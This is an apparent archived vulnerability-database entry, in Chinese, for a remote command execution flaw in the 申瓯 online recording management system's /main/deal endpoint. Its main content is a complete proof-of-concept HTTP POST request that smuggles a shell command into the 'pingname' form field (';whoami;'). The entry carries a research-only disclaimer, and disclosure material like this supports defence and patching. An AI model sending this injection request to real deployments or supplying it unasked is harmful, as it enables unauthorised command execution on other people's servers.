---
title: 申瓯在线录音管理系统 /main/deal 远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: 申瓯
published: '2024-05-09 18:34:56'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/cb67068f-e93f-4303-9073-0deb6ec76232
biupoc_url: https://poc.biu.life/ti/Vo64tmWnyt6RuH3j5AhBXcRBBpPND9ycvK5jOSjNNihW9OlxIhG3o3OiHc0nQV-cf_5G926m9VOXrbAn95bOoNtJrkJ2wCZ3PoOD0GSprgGJ4bTl5PN1VcrPn1yV
references:
- https://stack.chaitin.com/vuldb/detail/cb67068f-e93f-4303-9073-0deb6ec76232
---

# 申瓯在线录音管理系统 /main/deal 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vo64tmWnyt6RuH3j5AhBXcRBBpPND9ycvK5jOSjNNihW9OlxIhG3o3OiHc0nQV-cf_5G926m9VOXrbAn95bOoNtJrkJ2wCZ3PoOD0GSprgGJ4bTl5PN1VcrPn1yV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：申瓯
- **收录日期**：2024-05-09 18:34:56
- **PoC 状态**：Public

## 描述

申瓯在线录音管理系统deal命令执行漏洞

## PoC

```http
POST /main/deal HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cache-Control: max-age=0
Connection: keep-alive
Content-Length: 36
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

addr_value=219&pingname=;whoami;
```

独立文件：[`pocs/2024/2024_申瓯在线录音管理系统-main-deal-远程命令执行漏洞.http`](../../pocs/2024/2024_申瓯在线录音管理系统-main-deal-远程命令执行漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/cb67068f-e93f-4303-9073-0deb6ec76232
